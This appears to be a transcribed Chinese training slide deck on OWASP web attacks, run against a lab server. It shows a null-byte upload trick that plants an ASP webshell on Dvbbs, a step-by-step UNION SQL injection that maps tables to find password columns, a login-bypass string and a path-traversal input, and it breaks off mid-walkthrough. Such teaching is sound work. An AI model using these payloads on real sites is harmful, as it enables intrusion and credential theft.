## 恶意代码执行

| A3 | 恶意代码执行<br>Malicious File Execution | 1.如果Web应用允许用户上传文件，但对上传文件名未作适当的过滤时，用户可能上载恶意的脚本文件（通常是Web服务器支持的格式，如ASP，PHP等）；<br>2. 脚本文件在Include子文件时，如果Include路径可以被用户输入影响，那么可能造成实际包含的是黑客指定的恶意代码；<br>上述两种情况是造成恶意代码执行的最常见原因。 |
|---|---|---|

- 目标：将WebShell或木马程序上传到服务器中！
- 方法：一种情况是Web应用提供了上传接口；还有一种情况是通过SQL注入直接利用底层数据库或操作系统的上传接口。第二种方法在SQL注入部分再介绍。

<!-- slide: 47 -->

## 恶意代码执行：Case dvbbs

- ‘将提交表单的filepath字段赋值给formPath变量
- formPath=upload.form("filepath")
- ……
- ‘检查文件扩展名，必须是图像文件
- if CheckFileExt(fileEXT)=false then
- ……
- ’利用formPath变量生成最终保存在服务器的文件名
- filename=formPath&year(now)&month(now)&day(now)&hour(now)&minute(now)&second(now)&ranNum&"."&fileExt
- ……
- ‘存盘
- file.SaveToFile Server.mappath(filename)
- filepath
- formPath
- filename
- 存盘
- 用户输入
- Dvbbs是国内著名的开源论坛，其7.2 SP2版本以下都存在一个严重的任意文件上传漏洞。漏洞点在用户修改个人资料时允许从本地上传图像做头像，主要代码片段如下（upfile.asp）：

<!-- slide: 48 -->

## 恶意代码执行：Case dvbbs

- Step 1.注册一个普通用户，并修改基本资料，其中提供了头像上传界面。


动网先锋论坛--修改基本资料（Microsoft Internet Explorer），地址 http://192.168.230.2/dvbbs/mymodify.asp。导航：控制面板首页、基本资料修改、用户密码修改、联系资料修改、用户…（截断）。
基本设置选项：
- 性别：请选择您的性别；酷哥（选中）、靓妹。
- 生日：如不想填写，请全部留空；年、月、日下拉框。
- 头像：您可以选择一个个性图片，当你发表时将显示在您的名字下方。如果你填写了下面的自定义头像部分，那么你的头像以自定义的为准。否则，请你留空自定义头像的所有栏目！
- 关于自定义头像：你也可以在这里给出你自定义头像的 URL 地址，头像的高度和宽度(像素)。如果不想要自定义头像，请将相应栏目全部留空！
- 论坛头像选择：image27.gif；[头像预览]。Browse...、上传。
- 自定义头像地址：userface/image27.gif；宽度 32（0—120的整数）；高度 32（0—120的整数）。



<!-- slide: 49 -->

## 恶意代码执行：Case dvbbs

- Step 2. 为了更仔细了解这个页面，使用IE的查看源码功能，发现文件上传是一个Iframe.


```html
</tr>
<tr>
  <td width="*" class=tablebody1>
<iframe name="ad" frameborder=0 width=250 height=26 scrolling=no src=reg_upload.asp></iframe>
<br>自定义头像地址: <input type="TEXT" name="myface" size=30 maxlength=100 value=userface/image27
<br>宽&nbsp;&nbsp;&nbsp;&nbsp;度: <input type="TEXT" name="width" size=3 maxlength=3 value=32>0-
<br>高&nbsp;&nbsp;&nbsp;&nbsp;度: <input type="TEXT" name="height" size=3 maxlength=3 value=32>0-
<br>
```
（末端文字被截图裁切，仅转录可见部分。）


Microsoft Internet Explorer 页面：`http://192.168.230.2/dvbbs/reg_upload.asp`；菜单 File、Edit、View、Favorites、Tools、Help；Back、Search、Favorites；Address；文件输入框、Browse...、上传。
- Step 3. 直接在IE中访问这个iframe页面，出现了一个简洁的上传接口.

<!-- slide: 50 -->

## 恶意代码执行：Case dvbbs

- Step 4. 再仔细查看这个页面的源代码，发现filepath字段.可惜是隐藏的，注意编码方式：multipart/form-data。


```html
99   <td class=tablebody1>
100 <form name="form" method="post" action="upfile.asp" enctype="multipart/form-data" >
101 <input type="hidden" name="filepath" value="uploadFace">
102 <input type="hidden" name="act" value="upload">
103 <input type="file" name="file1">
104 <input type="hidden" name="fname">
105 <input type="submit" name="Submit" value="上传" onclick="fname.value=file1.value,parent.document.forms[0].Subm
106 parent.document.forms[0].Submit2.disabled=true;">
107 </form>
```
截图右侧105行截断。


- Step 5. 打开WebScarab，设置IE代理为本地8008端口，并使用WebScarab的揭示隐藏字段的功能：
WebScarab → Proxy → Miscellaneous。可见主标签：Summary、Messages、Proxy、Manual Request、WebServices；子标签 Listeners、Manual Edit、Bean Shell、Miscellaneous。选项：Reveal hidden fields in HTML pages: ☑（红圈）；Prevent browser from caching content: ☐；Inject known cookies into requests: ☐；Get cookies from responses: ☑。


旧版 Internet Explorer，Address: `http://192.168.230.2/dvbbs/reg_upload.asp`。
- [hidden field name = 'filepath']: uploadFace
- [hidden field name = 'act']: upload
- 文件输入框，Browse...
- [hidden field name = 'fname']: 空
- 上传


- 揭示隐藏字段

<!-- slide: 51 -->

## 恶意代码执行：Case dvbbs

- Step 6. 我们在filepath后面追加上\web.asp@
- 然后把我们要上传的恶意asp文件（一个asp编写的远程控制页面，也即通常说的WebShell）改名为web.jpg，上传；


Internet Explorer，Address: `http://192.168.230.2/dvbbs/reg_upload.asp`。
- [hidden field name = 'filepath']: `uploadFace\web.asp@`（可见首字母边缘裁切）
- [hidden field name = 'act']: upload
- 文件输入框可见部分 `Hack\upload\web.jpg`，Browse...
- [hidden field name = 'fname']: 空
- 上传



<!-- slide: 52 -->

## 恶意代码执行：Case dvbbs

- Step 7.注意打开webscarab的拦截功能


WebScarab → Proxy → Manual Edit. 菜单 File、View、Tools、Help；主标签 Summary、Messages、Proxy、Manual Request、WebServices、Spider、Extensions；子标签 Listeners、Manual Edit、Bean Shell、Miscellaneous。
Intercept requests: ☑（红圈）；Case Sensitive Regular Expressions?: ☐；Methods: GET、POST（红框）、HEAD、PUT、DELETE、TRACE、PROPFIND、OPTIONS；Include Paths matching: `.*`；Exclude paths matching: 图中列出 gif、jpg、png、css、js、ico、swf、axd 的正则匹配；Intercept responses: ☐。



<!-- slide: 53 -->

## 恶意代码执行：Case dvbbs

- Step 8.关键一步：将@替换为16进制的00,于是
- formPath=uploadFace\web.asp\0
- 服务器端最后生成的
- Filename = formPath&时间&.&jpg
- 因此web.jpg文件上传后，服务器保存为
- Filename=uploadFace\web.asp


WebScarab 请求窗口 Parsed / Raw；Method: POST；URL: `http://192.168.230.2:80/dvbbs/upfile.asp`。
Headers: Accept: image/gif, image/x-xbitmap, image/jpeg, image/pjpeg, application/x-shockwave...；Referer: `http://192.168.230.2/dvbbs/reg_upload.asp`；Accept-Language: zh-cn；Content-Type: multipart/form-data; boundary（边界值末尾7d734b51900fe）；Accept-Encoding: gzip, deflate；User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1; .NET CLR 1.1.4322)；Host: 192.168.230.2；Content-Length: 23908；Proxy-Connection: Keep-Alive；Pragma: no-cache；Cookie: aspsky（含userhidden、password、userid、userclass等字段，凭证值不复制）。
MultiPart / Hex 面板，列 Position、0–F、String；可见 `Content-Disposition: form-data; name="filepath"` 及 `uploadFace\web.asp@`。红框指向偏移00000070行的 `40` 字节，原图红字标注“替换为00”。



> 备注：http://www.yunsec.net/a/security/web/jbst/2012/0212/10080.html

<!-- slide: 54 -->

## 恶意代码执行：Case dvbbs

- Step 8.访问web.asp，显示出我们的webshell，登录密码是12345；
十七内测版 - Microsoft Internet Explorer。Address: `http://192.168.230.2/dvbbs/uploadFace/web.asp`。页面：请您输入密码：［空输入框］ 登陆。
- 这种攻击又成为“空字节注入”，通常适用于multipart/form-data方式提交的HTTP请求，且一般文件上传都使用此类请求。
- 空字节可以被插入到文件名，这样文件名可以被添加任意扩展名，而写入文件的时候，空字节以后的部分都会被忽略掉。
- 。

<!-- slide: 55 -->

## 防范措施

- 首先编码者需要对上传页面代码严格把关，特别是在保存文件的时候，考察可能出现的异常字符，如../，..\，空字符等。
- 其次，对文件扩展名检查要采取“允许jpg,gif…”这样的检查，而不要采取“不允许asp…”这样的检查；例如IIS允许执行.asa类型的脚本。案例：
- http://www.krcert.or.kr/english_www/inc/download.jsp?filename=IN2005016.pdf
- 最好对上传文件的目录设置不可执行，这可以通过web服务器配置加固实现。

<!-- slide: 56 -->

## 目录

- Web对象直接引用
- 二
- 三
- 四
- 恶意代码执行
- 一
- 背景
- 注入攻击
- 五
- 跨站脚本攻击
- 六
- Google Hack
- OWASP漏洞攻防
- 七

<!-- slide: 57 -->

## 注入攻击：OWASP 2007 Top 2

| A2 | 注入<br>Injection Flaws | 如果Web应用没有对攻击者的输入进行适当的编码和过滤，就用于构造数据库查询或操作系统命令时，可能导致注入漏洞。<br>攻击者可利用注入漏洞诱使Web应用执行未预见的命令（即命令注入攻击）或数据库查询（即SQL注入攻击）。 | 搜索用户 |
|---|---|---|---|

- 目标：借Web应用的”刀“来攻击服务器数据库或操作系统
- 方法：检查Web应用调用数据库服务器或操作系统功能所有调用点，检查是否能构造恶意输入，进而影响调用命令。下面重点讲解SQL Injection。
Web系统逐渐成为企业安全边界之一：原示意分网络层及应用层；网络层包括防火墙、加固OS、Web服务器、应用服务器，应用层为定制的应用程序，右侧为数据库、历史遗留系统、Web Services、文件目录、人力系统、计费系统。图示应用层攻击跨过网络层防护，表明仅使用防火墙、SSL、IDS等网络层措施无法阻止或检测应用层攻击。
- 操作系统
- Web应用
- 数据库服务器
- 恶意输入../../../etc/passwd
- OK!
- 1
- 2
- 3
- 调用数据库查询
- 直接调用操作系统命令
- 通过数据库调用操作系统命令

<!-- slide: 58 -->

## SQL Injection：字符串参数

- /login.asp
- 管理员


管理员登录
- 用户名称：admin
- 用户密码：●●●●●●●●
- 验证码：2001；请在左边输入 2001
- 确认、清除


- 管理员
- 程序员考虑的场景:
- Username: admin
- Password: p@$$w0rd
- SELECT COUNT(*)
- FROM Users
- WHERE username='admin' and password='p@$$w0rd'
- 登录成功！

<!-- slide: 59 -->

## SQL Injection ：字符串参数

- 程序员未预料到的结果……
- Username: admin' OR 1=1 --
- Password: 1
- SELECT COUNT(*)
- FROM Users
- WHERE username='admin' OR 1=1 -- 'and password='1'


管理员登录
- 用户名称：`admin' or 1=1--`
- 用户密码：●
- 验证码：6796；请在左边输入 6796
- 确认、清除


- /login.asp
- 攻击者
- 登录成功！
- ‘是SQL字符串变量的定界符
- 攻击关键
- 通过定界符成功地将攻击者的意图注入到SQL语句中！
- 通过注释保证SQL语句正确！
- --是MS SQL的注释符

> 备注：SQL命令对于传入的字符串参数是用单引号字符所包起来。（但连续2个单引号字符，在SQL数据库中，则视为字符串中的一个单引号字符）
SQL命令中，可以注入注解（连续2个减号字符 -- 后的文字为注解，或“/*”与“*/”所包起来的文字为注解）

<!-- slide: 60 -->

## SQL Injection可能影响的系统

- 几乎所有的关系数据库系统和相应的SQL语言都面临SQL注入的潜在威胁
  - MS SQL Server
  - Oracle
  - MySQL
  - MS Access
  - Postgres, DB2, Sybase, Informix, 等等
- 各种后台语言/系统进行数据库访问的方式
  - ASP, JSP, PHP
  - 访问后台数据库的Perl和CGI脚本
  - XML, XSL 和XSQL
  - VB, MFC, 以及其他基于ODBC的工具和API
  - 等等

<!-- slide: 61 -->

## SQL Injection：数字参数

- 管理员
- 程序员考虑的场景:
- age: 20
- SELECT name, age, location
- FROM Users
- WHERE age>20
- 程序员未预料到的结果……
- age: 1000000 union select name, age, password from users
- SELECT name, age, location
- FROM Users
- WHERE age>999 union select name, age, password from users
- Fact：
- 大多数程序员都注意到了’的问题，他们用’’来代替用户输入的’，从而防止字符串SQL注入；
- 但很多人缺忽略了同样严重的数字注入问题。其防范方法是检查用户输入的数字是否合法。
- Union暴库是常见的注入方法
- Union语法要求前后两句SQL中Select的数据项类型和数量一致;这两句sql都符合string,int,string的模式
- >999是不可能符合的条件，这样union的结果就只剩第二句sql查询的内容

> 备注：暴库，就是通过一些技术手段或者程序漏洞得到数据库的地址，并将数据非法下载到本地。黑客非常乐意于这种工作，为什么呢？因为黑客在得到网站数据库后，就能得到网站管理账号，对网站进行破坏与管理，黑客也能通过数据库得到网站用户的隐私信息，甚至得到服务器的最高权限。

看看这里，了解union的作用
http://www.w3school.com.cn/sql/sql_union.asp

<!-- slide: 62 -->

## 打开论坛，不用登录，直接查看用户属性



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；Address: `http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=1`。
用户资料 Admin；我的联系方式：邮件地址 yourmail@server.com；最新发表的帖子：No Matches Found...；用户名：Admin；总发贴数：1；个人主页：没有个人主页；返回上一页。


- SQL Injection：Case
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=1

<!-- slide: 63 -->

## 一个简单的测试显示这里可能存在注入漏洞。从错误看出是MS SQL Server。

从链接的形式id=?来看应该可能是数字型。因此’报错是必然的。

从报错来看，程序员把’替换成了’’

- SQL Injection：Step 1


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；Address: `http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2'`。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]第 1 行：'' 附近有语法错误。
/bbs/pop_profile.asp，行84


- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2’

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2’

id估计是数字，所以，加一个字符，进行试错
从错误的形式可以看出数据库出错了，因此，这里肯定有读写数据库的操作，因此可能可以进行数据库注入
竟然有异常信息，透露了很多重要信息

<!-- slide: 64 -->

## 用—试验，发现出来了一部分数据，test用户名及其email地址，这证明至少有一条SQL正确运行。

但是依然有SQL报错，很可能是后台有两条SQL语句都分别用到了id变量，而两语句使用的环境不同。



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；Address: `http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2--`；用户栏 test。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]第 1 行：'2' 附近有语法错误。
/bbs/pop_profile.asp，行207
邮件地址：teset@te.com


- SQL Injection：Step 2
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2--

--是注释符号，后面的数据库查询代码都被忽略了
出现了邮件地址结果，因此说明至少有一部分数据库查询代码正确
而依然有错误，说明后面的sql语句出错

两个sql查询语句在不同的代码行，分别用来获取用户不同信息

<!-- slide: 65 -->

## 实际情况是第一条SQL是where id=? …，第二条SQL是where (id=?) and (xx=xx)

因此要第二条不错，id只能用2)--，但这样第一条又会出错，难以两全。

从错误行号来看，第一句SQL位于84行，第二句SQL位于207行。

- SQL Injection：Step 3


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；Address: `http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2)--`。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]第 1 行：')' 附近有语法错误。
/bbs/pop_profile.asp，行84


- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2)--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2)--

Where (id = 2)—) and （xx=xx)

<!-- slide: 66 -->

## 对于Select查询，几乎都可以用Union查询来暴库。
Union要求前后两句对应的数据项数量相同，类型一致，因此需要首先检查第一句SQL的数据项数量。
方法是用order by n，逐步增加n。

- SQL Injection：Step 4


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；Address: `http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2%20order%20by%2030--`；用户栏 test。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'order' 附近有语法错误。
/bbs/pop_profile.asp，行207
邮件地址：teset@te.com


- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 order by 30—

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 order by 30—

看select有多少字段

<!-- slide: 67 -->

## N=30正常，N=31错误！因此第一句SQL有30项。

- SQL Injection：Step 5


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；Address: `http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2%20order%20by%2031--`。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]ORDER BY 子句中的位置号 31 超过了选择列表中项数目。
/bbs/pop_profile.asp，行84


- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 order by 31--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 order by 31--

<!-- slide: 68 -->

## 由于union还要求类型一致，30项要逐个猜测类型是不现实的，因此用通配符null! 准备30个null。提示这个错误的原因说明前一句sql中有image类型，而union缺省是distinct的，要解决这个问题，使用union all即可。



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏可见开头：`http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2%20union%20select%20null,null,null,null,nu`（右端截断）。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]不能以 DISTINCT 方式选择 text、ntext 或 image 数据类型。
/bbs/pop_profile.asp，行84


- SQL Injection：Step 6
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 union select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null—

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 union select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null—

Union的作用是两个联合在一起的sql查询的结果集的并集,union除重,union all不除重
Union 只需要类型一致,如果传入的是null的话,实际上没有进行查询

<!-- slide: 69 -->

## 使用Union All后，
终于又看到了test的信息。



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏开头：`http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2%20union%20all%20select%20null,null,null,`（右端截断）。用户资料 test。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。
/bbs/pop_profile.asp，行207
我的联系方式；邮件地址：teset@te.com


- SQL Injection：Step 7
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 union all select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null—

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=2 union all select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null--

<!-- slide: 70 -->

## 调整union第一句的条件为
“不可能满足”，
这样显示出来的始终是第二句,
即使为null

- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null—


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏开头：`http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9%20union%20all%20select%`（右端截断）。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。
/bbs/pop_profile.asp，行207
邮件地址：No address specified...


- SQL Injection：Step 8
- 这两个位置显示的是30项null中的某两个。因此可以利用这里来回显信息！

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null--

<!-- slide: 71 -->

## 需要找到这两个数据位于30个null中的何处。首先试验把第二个null换成字符型的’null’。错误提示有语法错误。



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏开头：`http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9%20union%20all%20select%20null,'null',null,null,`（右端截断）。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'null' 附近有语法错误。
/bbs/pop_profile.asp，行84


- SQL Injection：Step 9
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,'null',null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null—

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,'null',null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null—

Select可以加入

<!-- slide: 72 -->

## 如果对SQL语法熟悉的话，
就知道有一个char函数可供利用



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏开头：`http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9%20union%20all%20select%20null,char(64),null,n`（右端截断）。用户资料显示 @。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。
/bbs/pop_profile.asp，行207
我的联系方式；邮件地址：No address specified...


- SQL Injection：Step 10
- 64是@的ASCII码数值，10进制。@成功回显
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,char(64),null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,char(64),null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null--

为什么可以用char(64)，应该是直接返回了@（或A），而没有从表里查

The following MySQL statement returns character values (according to the ASCII table) of the integers 67, 72, 65 and 82.
SELECT CHAR(67,72,65,82);

<!-- slide: 73 -->

## SQL Injection：Step 11

- 试出两个回显点的位置：


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏可见片段：`y&id=9%20union%20all%20select%20null,char(64),null,char(65),null,`（首尾截断）。用户栏 @。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'
[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union'（后续右端截断）。
/bbs/pop_profile.asp，行207
邮件地址：A


- 第二个null位置回显于此处
- 第四个null位置回显于此处
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,char(64),null,char(65),null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,char(64),null,char(65),null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null--

<!-- slide: 74 -->

## SQL Injection：Step 12



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer；SIEMENS；地址栏可见片段 `on%20all%20select%20null,password,null,null,null,null,null,null,null,null,null,`（首尾截断）。
Microsoft VBScript 编译器错误 错误 '800a03f6'
缺少 'End'
/iisHelp/common/500-100.asp，行242
Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e37'
[Microsoft][ODBC SQL Server Driver][SQL Server]对象名 'users' 无效。
/bbs/pop_profile.asp，行84


- 把后面的sql替换成select null,password,null,...,null from users的形式，
- 希望能显示一个密码，但是失败了。
- 系统不存在users表。
- 再猜测几个表发现依然失败。
- 看来仅仅靠猜测是不行的。
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,name,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from users--

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,password,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from users--

<!-- slide: 75 -->

## 不同的数据库都有系统表，可以利用来枚举表结构

- 在不同的DBMS枚举表结构
  - MS SQL
    - SELECT name FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = ‘表名 ')
    - sp_columns tablename (这个存储过程可以列举表的字段名)
  - MySQL
    - show columns from tablename
  - Oracle
    - SELECT * FROM all_tab_columnsWHERE table_name=‘表名'

<!-- slide: 76 -->

## 数据库系统表

- Oracle
  - SYS.USER_OBJECTS
  - SYS.TAB
  - SYS.USER_TABLES
  - SYS.USER_VIEWS
  - SYS.ALL_TABLES
  - SYS.USER_TAB_COLUMNS
  - SYS.USER_CATALOG
- MySQL
  - mysql.user
  - mysql.host
  - mysql.db
- MS Access
  - MsysACEs
  - MsysObjects
  - MsysQueries
  - MsysRelationships
- MS SQL Server
  - sysobjects
  - syscolumns
  - systypes
  - sysdatabases

> 备注：This is a list of some of the useful metadata system tables in different databases.

<!-- slide: 77 -->

## SQL Injection：Step 13

- 查询一下是否有列名为pass(word)的表，
- 首先简单测试一下：
- Select name from syscolumns where name like ‘%p%’
- http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,name,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from syscolumns where name like char(0x25)%2Bchar(0x70)%2Bchar(0x25)--


Internet Explorer；用户资料：parent_obj

地址栏可见截断部分：`...null%20from%20syscolumns%20where%20name%20like%20char(0x25)%2Bchar(0x70)%2Bchar(0x25)--`

Microsoft VBScript 编译器错误 错误 '800a03f6'

缺少 'End'

/iisHelp/common/500-100.asp，行242

Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'

[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。

/bbs/pop_profile.asp，行207
我的联系方式；邮件地址：No address specified...


- 有一列为parent_obj符合条件

> 备注：%是模糊查询,中间有p的字段

<!-- slide: 78 -->

## SQL Injection：Step 15



Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer
地址栏显示内部教学论坛的 pop_profile.asp，mode=display，id参数中含截断的 UNION ALL SELECT 查询。
用户资料：FORUM_FORUM

Microsoft VBScript 编译器错误 错误 '800a03f6'

缺少 'End'

/iisHelp/common/500-100.asp，行242

Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'

[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。

/bbs/pop_profile.asp，行207
我的联系方式；邮件地址：F_PASSWORD_NEW


- 下面的查询列出所有含有类似pass列的表名和列名：
- Select sysobjects.name, syscolumns.name from syscolumns, sysobjects where syscolumns.name like ‘%pass%’ and sysobject.type=‘U’ and sysobject.id=syscolumns.id
- 系统中有一个FORUM_FORUM表，含有一列F_PASSWORD_NEW

> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,sysobjects.name,null,syscolumns.name,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from syscolumns,sysobjects where syscolumns.name like char(0x25)%2Bchar(0x70)%2Bchar(0x61)%2Bchar(0x73)%2Bchar(0x73)%2Bchar(0x25) and sysobjects.type=char(0x55) and sysobjects.id=syscolumns.id--

<!-- slide: 79 -->

## SQL Injection：Step 16

- 但是我们对Forum_Forum这个表不感兴趣，所以查一下结果数目。使用count(*)查询结果为2；


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer
地址栏显示同一内部论坛查询，包含截断的 count(*) 表达式。
用户资料：2

Microsoft VBScript 编译器错误 错误 '800a03f6'

缺少 'End'

/iisHelp/common/500-100.asp，行242

Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'

[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。

/bbs/pop_profile.asp，行207
我的联系方式；邮件地址：2



> 备注：http://192.168.230.2/bbs/pop_profile.asp?mode=display&id=9 union all select null,count(*),null,count(*),null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from syscolumns,sysobjects where syscolumns.name like char(0x25)%2Bchar(0x70)%2Bchar(0x61)%2Bchar(0x73)%2Bchar(0x73)%2Bchar(0x25) and sysobjects.type=char(0x55) and sysobjects.id=syscolumns.id--

<!-- slide: 80 -->

## SQL Injection：Step 17

- 因此对后一句使用order by 2 desc（可以反复多试一下不同的排序方式）直到最后显示出表名FORUM_MEMBERS中含有M_PASSWORD列；


Siemens Training Forum SQL版 V2001 - Microsoft Internet Explorer
地址栏可见截断的 char() 编码及 sysobjects.type 条件。
用户资料：FORUM_MEMBERS

Microsoft VBScript 编译器错误 错误 '800a03f6'

缺少 'End'

/iisHelp/common/500-100.asp，行242

Microsoft OLE DB Provider for ODBC Drivers 错误 '80040e14'

[Microsoft][ODBC SQL Server Driver][SQL Server]在关键字 'union' 附近有语法错误。

/bbs/pop_profile.asp，行207
